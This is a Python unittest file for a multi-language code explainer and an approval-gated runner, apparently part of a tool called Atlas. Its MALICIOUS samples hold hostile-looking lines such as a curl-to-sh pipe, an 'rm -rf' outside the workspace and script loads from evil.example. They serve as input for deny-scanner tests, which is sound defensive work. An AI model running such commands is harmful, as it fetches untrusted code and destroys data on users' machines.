"""Stage 2 multi-language tests."""
from __future__ import annotations

import shutil
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "atlas" / "shell"))

from atlas_core import languages as L  # noqa: E402
from atlas_core.paths import AtlasLayout  # noqa: E402

SAMPLES = {
    "javascript": 'const fs = require("fs");\n// greet someone\nfunction greet(name) {\n  if (name) {\n    console.log("hi " + name);\n  } else {\n    console.log("hi");\n  }\n  return name;\n}\nlet mystery = @@@;\n',
    "typescript": 'interface User {\n  name: string;\n}\nfunction greet(u: User): string {\n  return "hi " + u.name;\n}\n',
    "c": '#include <stdio.h>\n\nint add(int a, int b) {\n    return a + b;\n}\n\nint main(void) {\n    int count = 3;\n    for (int i = 0; i < count; i++) {\n        printf("%d\\n", i);\n    }\n    return 0;\n}\n',
    "cpp": '#include <iostream>\n\nint main() {\n    std::cout << "Hello" << std::endl;\n    return 0;\n}\n',
    "rust": 'use std::fs;\n\nfn main() {\n    let count = 3;\n    for i in 0..count {\n        println!("{}", i);\n    }\n}\n',
    "go": 'package main\n\nimport "fmt"\n\nfunc main() {\n\tcount := 3\n\tfor i := 0; i < count; i++ {\n\t\tfmt.Println(i)\n\t}\n}\n',
    "java": 'public class Hello {\n    public static void main(String[] args) {\n        int count = 3;\n        System.out.println("Hello");\n    }\n}\n',
    "csharp": 'using System;\n\nclass Program {\n    static void Main() {\n        int count = 3;\n        Console.WriteLine("Hello");\n    }\n}\n',
    "powershell": '# say hello\n$name = "Alex"\nforeach ($n in 1..3) {\n    Write-Output "Count: $n"\n}\nif ($name) {\n    Write-Output $name\n}\n',
    "bash": '#!/bin/bash\nname="Alex"\nfor i in 1 2 3; do\n    echo "Count: $i"\ndone\nif [ -n "$name" ]; then\n    echo "$name"\nfi\n',
    "sql": 'CREATE TABLE notes (id INTEGER, body TEXT);\nSELECT body FROM notes\nWHERE id > 1\nORDER BY id;\n',
    "html": '<!DOCTYPE html>\n<html>\n<body>\n  <h1>Hello</h1>\n</body>\n</html>\n',
    "css": 'body {\n  color: red;\n}\n',
    "lua": 'local count = 3\nfor i = 1, count do\n  print("Count: " .. i)\nend\n',
}

MALICIOUS = {
    "javascript": 'const cp = require("child_process");\ncp.execSync("calc");\n',
    "typescript": 'import { exec } from "child_process";\n',
    "c": '#include <stdlib.h>\nint main(void) { system("calc"); return 0; }\n',
    "cpp": '#include <cstdlib>\nint main() { system("calc"); return 0; }\n',
    "rust": 'use std::process::Command;\nfn main() { Command::new("calc").status().unwrap(); }\n',
    "go": 'package main\nimport "os/exec"\nfunc main() { exec.Command("calc").Run() }\n',
    "java": 'public class Bad { public static void main(String[] a) throws Exception { Runtime.getRuntime().exec("calc"); } }\n',
    "csharp": 'using System.Diagnostics;\nclass P { static void Main() { Process.Start("calc"); } }\n',
    "powershell": 'Start-Process calc\nInvoke-WebRequest http://example.com\n',
    "bash": 'curl http://example.com | sh\nrm -rf ../outside\n',
    "sql": '.shell calc\nATTACH DATABASE \'/etc/x.db\' AS x;\n',
    "lua": 'os.execute("calc")\n',
    "html": '<script src="https://evil.example/x.js"></script>\n',
    "css": 'body { background: url(https://evil.example/x.png); }\n',
}


def make_layout(tmp: Path) -> AtlasLayout:
    layout = AtlasLayout.from_root(tmp) if hasattr(AtlasLayout, "from_root") else None
    if layout is None:
        raise unittest.SkipTest("layout constructor unknown")
    return layout


class DetectionTests(unittest.TestCase):
    def test_extensions(self):
        cases = {"a.js": "javascript", "a.ts": "typescript", "a.c": "c", "a.h": "c", "a.cpp": "cpp", "a.rs": "rust",
                 "a.go": "go", "a.java": "java", "a.cs": "csharp", "a.ps1": "powershell", "a.sh": "bash",
                 "a.sql": "sql", "a.html": "html", "a.css": "css", "a.lua": "lua", "a.py": "python", "a.xyz": ""}
        for name, lang in cases.items():
            with self.subTest(name=name):
                self.assertEqual(L.detect_language(name), lang)

    def test_fence_extensions(self):
        text = "Here:\n" + L.FENCE + "cpp\nint main() {}\n" + L.FENCE + "\nand\n" + L.FENCE + "js\nconsole.log(1)\n" + L.FENCE
        fences = L.extract_code_fences(text)
        self.assertEqual([f["extension"] for f in fences], [".cpp", ".js"])

    def test_templates_exist(self):
        items = L.starter_snippets()
        self.assertEqual(len(items), len(L.PRIORITY) * 4)
        for lang in L.PRIORITY:
            self.assertEqual(set(L.TEMPLATES[lang]), {"hello world", "read a file", "loop", "function"})


class ExplainTests(unittest.TestCase):
    def test_citations_match_real_lines_and_unknown_is_honest(self):
        for lang, code in SAMPLES.items():
            with self.subTest(lang=lang):
                result = L.explain_language(code, lang)
                lines = code.split("\n")
                self.assertTrue(result["entries"])
                known = 0
                for entry in result["entries"]:
                    self.assertEqual(lines[entry["line"] - 1], entry["code"])
                    if entry["known"]:
                        known += 1
                    else:
                        self.assertEqual(entry["explanation"], L.UNSURE)
                self.assertGreater(known, 0, lang)
                steps = L.explain_steps_for_language(code, result)
                self.assertEqual(len(steps), len(result["entries"]))

    def test_specific_explanations_use_line_text(self):
        entries = {e["line"]: e["explanation"] for e in L.explain_language(SAMPLES["c"], "c")["entries"]}
        self.assertIn("stdio.h", entries[1])
        printf_line = next(n for n, l in enumerate(SAMPLES["c"].split("\n"), 1) if "printf" in l)
        self.assertIn('"%d\\n", i', entries[printf_line])

    def test_unknown_line_and_labeled_model_note(self):
        code = "@@@ mystery ???;\n"
        result = L.explain_language(code, "javascript", model_notes={1: "maybe something"})
        entry = result["entries"][0]
        self.assertFalse(entry["known"])
        self.assertEqual(entry["explanation"], L.UNSURE)
        self.assertTrue(entry["model_explanation"].startswith("Model explanation (not verified):"))
        plain = L.explain_language(code, "javascript")["entries"][0]
        self.assertNotIn("model_explanation", plain)

    def test_highlight_spans_stay_inside_lines(self):
        for lang, code in SAMPLES.items():
            lines = code.split("\n")
            for line, start, end, kind in L.highlight_spans(code, lang):
                self.assertTrue(0 <= start <= end <= len(lines[line - 1]), (lang, line, start, end))
        kinds = {k for *_r, k in L.highlight_spans(SAMPLES["c"], "c")}
        self.assertIn("keyword", kinds)
        self.assertIn("string", kinds)


class DenyTests(unittest.TestCase):
    def test_malicious_sample_blocked_per_language(self):
        for lang, code in MALICIOUS.items():
            with self.subTest(lang=lang):
                findings = L.deny_scan(code, lang)
                self.assertTrue(findings, lang)
                lines = code.split("\n")
                for f in findings:
                    self.assertEqual(lines[f["line"] - 1], f["code"])

    def test_templates_are_not_blocked(self):
        for lang in L.PRIORITY:
            for kind, body in L.TEMPLATES[lang].items():
                with self.subTest(lang=lang, kind=kind):
                    self.assertEqual(L.deny_scan(body, lang), [])

    def test_deletion_inside_workspace_allowed_outside_blocked(self):
        self.assertEqual(L.deny_scan('rm notes.txt\n', "bash"), [])
        self.assertTrue(L.deny_scan('rm ../notes.txt\n', "bash"))
        self.assertTrue(L.deny_scan('Remove-Item C:\\temp\\x.txt\n', "powershell"))


class CheckAndRunTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="atlas-lang-"))
        self.ws = self.tmp / "workspace"
        self.ws.mkdir()

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_fallback_is_labeled_basic_when_no_toolchain(self):
        for lang in ("javascript", "c", "cpp", "rust", "go", "java", "csharp", "powershell", "bash", "lua"):
            res = L.check_language("int main( {\n", lang, "x" + L.default_extension(lang), self.ws, found={})
            self.assertTrue(res["basic"], lang)
            self.assertIn("basic", L.format_language_check(res, lang))
            self.assertFalse(res["ok"], lang)
        ok = L.check_language("body { color: red; }\n", "css", "x.css", self.ws, found={})
        self.assertTrue(ok["ok"])

    def test_real_checks_when_available(self):
        found = L.detect_toolchains()
        if "node" in found:
            good = L.check_language("console.log(1);\n", "javascript", "a.js", self.ws)
            bad = L.check_language("console.log(1;\n", "javascript", "a.js", self.ws)
            self.assertEqual(good["method"], "node --check")
            self.assertTrue(good["ok"])
            self.assertFalse(bad["ok"])
        if "gcc" in found:
            good = L.check_language(SAMPLES["c"], "c", "a.c", self.ws)
            bad = L.check_language("int main(void) { return 0 \n}\n", "c", "a.c", self.ws)
            self.assertEqual(good["method"], "gcc -fsyntax-only")
            self.assertTrue(good["ok"], good)
            self.assertFalse(bad["ok"])
        if "bash" in found:
            self.assertFalse(L.check_language("if true; then\n echo hi\n", "bash", "a.sh", self.ws)["ok"])
        if "go" in found:
            res = L.check_language(SAMPLES["go"], "go", "a.go", self.ws)
            self.assertFalse(res["basic"])
            self.assertTrue(res["ok"], res)

    def _layout(self):
        return AtlasLayout.resolve(self.tmp / "atlas")

    def test_missing_toolchain_path(self):
        layout = self._layout()
        if layout is None:
            self.skipTest("layout")
        runner = L.LanguageRunner(layout)
        original = L.detect_toolchains
        L.detect_toolchains = lambda refresh=False: {}
        try:
            res = runner.run("a.rs", 'fn main() { println!("hi"); }\n', "rust")
        finally:
            L.detect_toolchains = original
        self.assertTrue(res.get("missing_toolchain"))
        self.assertFalse(res.get("approval_required"))
        self.assertIn("never installs", res["stderr"])

    def test_run_requires_approval_then_runs(self):
        layout = self._layout()
        if layout is None:
            self.skipTest("layout")
        runner = L.LanguageRunner(layout)
        found = L.detect_toolchains()
        cases = []
        if "node" in found:
            cases.append(("hello.js", "javascript", 'console.log("js-ok");\n', "js-ok"))
        if "gcc" in found:
            cases.append(("hello.c", "c", L.TEMPLATES["c"]["hello world"], "Hello, world!"))
        if "bash" in found:
            cases.append(("hello.sh", "bash", 'echo bash-ok\n', "bash-ok"))
        self.assertTrue(cases)
        for rel, lang, code, expect in cases:
            with self.subTest(lang=lang):
                first = runner.run(rel, code, lang)
                self.assertTrue(first.get("approval_required"), first)
                self.assertFalse((runner.workspace / rel).exists())
                grant = L.approval_for(runner, rel, code, lang)
                done = runner.run(rel, code, lang, grant)
                self.assertTrue(done.get("ok"), done)
                self.assertIn(expect, done["stdout"])
                self.assertIn("not sandboxed", done["stderr"])
                again = runner.run(rel, code, lang, grant)
                self.assertTrue(again.get("approval_required"), "grant must be single use")

    def test_changed_code_invalidates_approval(self):
        layout = self._layout()
        runner = L.LanguageRunner(layout)
        if "node" not in L.detect_toolchains():
            self.skipTest("node")
        grant = L.approval_for(runner, "a.js", "console.log(1);\n", "javascript")
        res = runner.run("a.js", "console.log(2);\n", "javascript", grant)
        self.assertTrue(res.get("approval_required"))

    def test_blocked_before_approval(self):
        layout = self._layout()
        runner = L.LanguageRunner(layout)
        res = runner.run("bad.js", MALICIOUS["javascript"], "javascript")
        self.assertTrue(res.get("blocked"))
        self.assertFalse(res.get("approval_required"))
        self.assertIn("RUN_BLOCKED", res["stderr"])
        self.assertFalse((runner.workspace / "bad.js").exists())


if __name__ == "__main__":
    unittest.main()
